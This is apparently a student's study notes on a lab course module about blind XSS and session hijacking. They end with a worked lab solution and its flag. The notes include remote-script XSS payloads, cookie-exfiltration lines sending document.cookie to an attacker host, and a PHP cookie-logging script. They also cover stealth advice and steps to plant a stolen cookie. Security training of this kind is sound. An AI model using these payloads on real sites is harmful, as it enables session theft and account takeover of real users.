# Session Hijacking (Cookie Stealing via XSS)

> Section notes: Blind XSS detection, loading a remote script to find vulnerable fields, and stealing cookies to hijack a session.

---

## 1. Overview

- Web apps use **cookies** to maintain a session across visits, so users don't have to log in every time.
- If an attacker **obtains a victim's cookie**, they can log in **as that user without their credentials**.
- With XSS, we can run JavaScript on the victim's browser, **collect their cookies**, and send them to our server.
- This is called **Session Hijacking**, also known as **Cookie Stealing**.

---

## 2. Blind XSS Detection

### What is Blind XSS?
- Occurs when the vulnerability is **triggered on a page we don't have access to**.
- Common in forms only visible to **certain users** (e.g., Admins).

### Typical locations
- Contact Forms
- Reviews
- User Details
- Support Tickets
- `User-Agent` HTTP header

### Practice target
- `/hijacking` — a **User Registration** page with multiple fields.
- Submitting a test user returns:
  > "Thank you for registering. An Admin will review your registration request."

### The core problem
- We **can't see** how our input is rendered (it only shows in an **Admin Panel** we don't have access to).
- Normal testing (watch for `alert()`) **doesn't work** here.

### Two key challenges
1. **Which field is vulnerable?** Any field could be the one.
2. **Which payload works?** The page may be vulnerable, but the exact payload may not match the injection context.

---

## 3. Loading a Remote Script (Detection Technique)

### The trick
- `<script>` tags can load **remote JavaScript** via `src`:

```html
<script src="http://OUR_IP/script.js"></script>
```

### Identifying the vulnerable field
- Change the requested file name to match the **field name** being tested:

```html
<script src="http://OUR_IP/username"></script>
```

- If a request for `/username` arrives at your server, the **username field is vulnerable**.

### Candidate payloads (from PayloadsAllTheThings)

```html
<script src=http://OUR_IP></script>
'><script src=http://OUR_IP></script>
"><script src=http://OUR_IP></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>
<script>$.getScript("http://OUR_IP")</script>
```

- Payloads starting with `'>` or `">` depend on the **backend injection context**.
- **Note:** without source code access, you can't write a precise payload — this is why **Blind XSS has a higher success rate against DOM XSS** type contexts.

### Setting up a listener

```shell
mkdir /tmp/tmpserver
cd /tmp/tmpserver
sudo php -S 0.0.0.0:80
```

### Testing process
- Use one payload across **all fields**, appending the field name:

```html
<script src=http://OUR_IP/fullname></script>   <!-- fullname field -->
<script src=http://OUR_IP/username></script>   <!-- username field -->
```

> **Tip:** Skip fields that are clearly validated/not useful:
> - **Email** — usually format-validated front-end and back-end.
> - **Password** — usually hashed, not shown in cleartext.
> This narrows down which fields are worth testing.

### Workflow
1. Submit the form with a payload in one field.
2. Wait a few seconds, check the terminal for a callback.
3. No callback → try the next payload/field.
4. Callback received → note the **working payload** and the **vulnerable field**.

---

## 4. Session Hijacking (Exploitation)

- Once you have a working payload and know the vulnerable field, proceed to exploitation.
- Similar structure to the **Phishing attack**: JavaScript payload + PHP script to receive and parse data.

### Cookie-stealing JavaScript payloads (PayloadsAllTheThings)

```javascript
document.location='http://OUR_IP/index.php?c='+document.cookie;
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

| Payload | Behavior | Stealth |
|---|---|---|
| `document.location=...` | **Navigates** the victim to your cookie-grabber page | More suspicious |
| `new Image().src=...` | Adds an **invisible image** request | **Less suspicious (preferred)** |

### Host the payload as `script.js`

```javascript
new Image().src='http://OUR_IP/index.php?c='+document.cookie
```

### Final XSS payload (loads the remote script)

```html
<script src=http://OUR_IP/script.js></script>
```

- Inject this into the **vulnerable field** found earlier.

---

## 5. Capturing & Parsing Cookies

### Problem with raw output
- Multiple cookies may come through, making it hard to tell which value belongs to which cookie name.

### Solution: PHP script to split and log cookies

**`index.php`:**

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

- Splits cookies on `;`, URL-decodes each, and logs **Victim IP + Cookie** to `cookies.txt`.
- Works even with **multiple victims** — all entries get appended in order.

### Run the server

```shell
sudo php -S 0.0.0.0:80
```

### What happens when the victim visits the page
- Two requests hit your server:
  1. `/script.js` (loads the cookie-stealing script)
  2. `/index.php?c=...` (sends the actual cookie)

```
10.10.10.10:52798 [200]: /script.js
10.10.10.10:52799 [200]: /index.php?c=cookie=f904f93c949d19d870911bf8b05fe7b2
```

### Check the log file

```shell
cat cookies.txt
```
```
Victim IP: 10.10.10.1 | Cookie: cookie=f904f93c949d19d870911bf8b05fe7b2
```

---

## 6. Using the Stolen Cookie

1. Navigate to `/hijacking/login.php`.
2. In Firefox, open the **Storage** tab in DevTools: `SHIFT+F9`.
3. Click **+** to add a new cookie:
   - **Name** = part **before** `=` in the stolen cookie
   - **Value** = part **after** `=`
4. **Refresh** the page.
5. Result: logged in as the victim (e.g., `Welcome Back Admin`).

---

## 7. Full Attack Workflow (Quick Reference)

1. Identify a Blind XSS target (form only visible to Admin/privileged users).
2. Skip fields unlikely to be vulnerable (validated email, hashed password).
3. Start a PHP listener (`sudo php -S 0.0.0.0:80`).
4. Test remote-script payloads per field, each pointing to `/fieldname`.
5. Confirm the vulnerable field via the incoming request.
6. Write the cookie-stealing payload to `script.js`.
7. Update the working XSS payload to load `script.js`.
8. Deploy the cookie-parsing `index.php` script.
9. Submit the payload in the vulnerable field.
10. Wait for the victim (Admin) to view it; check `cookies.txt`.
11. Add the stolen cookie via Firefox DevTools **Storage** tab on the login page.
12. Refresh to gain access as the victim.

---

## 8. Key Takeaways

- Session Hijacking = **stealing a session cookie** via XSS to impersonate the victim without credentials.
- **Blind XSS** means you can't see the rendered output, so detection requires an **out-of-band signal** (a request to your server).
- Loading a **remote script named after the field** lets you identify the vulnerable field from which request arrives.
- `new Image().src=...` is a **stealthier** cookie-exfiltration method than `document.location`.
- A PHP script that **parses and logs** cookies (and victim IP) scales to **multiple victims**.
- Stolen cookies can be **manually added** via browser DevTools to hijack the session.

---

## 9. Quick Recall (self-test)

- [ ] What makes an XSS vulnerability "Blind"?
- [ ] Why can't you just watch for `alert()` in a Blind XSS scenario?
- [ ] How does naming the remote script after the field name help detection?
- [ ] Which fields can usually be skipped when testing, and why?
- [ ] Why is `new Image().src=...` preferred over `document.location=...`?
- [ ] What does the cookie-parsing PHP script do with `document.cookie`'s raw value?
- [ ] How do you manually set a stolen cookie in Firefox to hijack a session?

---

## 10. To Revisit / Work On

- [ ] Redo the `/hijacking` registration lab and test each field for Blind XSS
- [ ] Set up the PHP listener and confirm field detection via `/fieldname` requests
- [ ] Write `script.js` with the cookie-stealing payload
- [ ] Deploy the cookie-parsing `index.php` and confirm `cookies.txt` output
- [ ] Practice adding a cookie manually via Firefox DevTools Storage tab
- [ ] Compare detection success rate against a DOM XSS context vs. this Blind XSS context
- [ ] Add screenshots of the registration form, terminal callbacks, and login bypass below

---

## 11. My Notes

<!-- Add your own observations, payloads tried, lab results, questions -->

Question 1
Try to repeat what you learned in this section to identify the vulnerable input field and find a working XSS payload, and then use the 'Session Hijacking' scripts to grab the Admin's cookie and use it in 'login.php' to get the flag.

> mkdir /tmp/tmpserver
> cd /tmp/tmpserver
> sudo php -S 0.0.0.0:80

after testing for all the input with :"><script src="http://10.10.17.43/test"></script>
it worked for 'profile picture url input'

so i close the php server. still in the /tmp/tmpserver directory
> nano script.js
content:
new Image().src='http://10.10.17.43/index.php?c='+document.cookie
> nano index.php
content :
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>

i start the php server again
> sudo php -S 0.0.0.0:80

then i submit this in the vulneranle field : "><script src=http://10.10.17.43/script.js></script> . Which is 'profile picture url input'

so i receive this at the server
[Tue Nov 10 14:33:33 2026] 10.129.234.166:44592 [200]: GET /index.php?c=cookie=c00k1355h0u1d8353cu23d

Then i Navigate to:

http://10.129.234.166/hijacking/login.php
Open the Storage tab in Firefox

Press SHIFT+F9 to bring up DevTools’ Storage panel.

1. Add the cookie manually

Click the + button to add a new cookie entry, and set:

Field	Value
Name	cookie
Value	c00k1355h0u1d8353cu23d

then i refrresh the login page

Answer : HTB{4lw4y5_53cur3_y0ur_c00k135} 
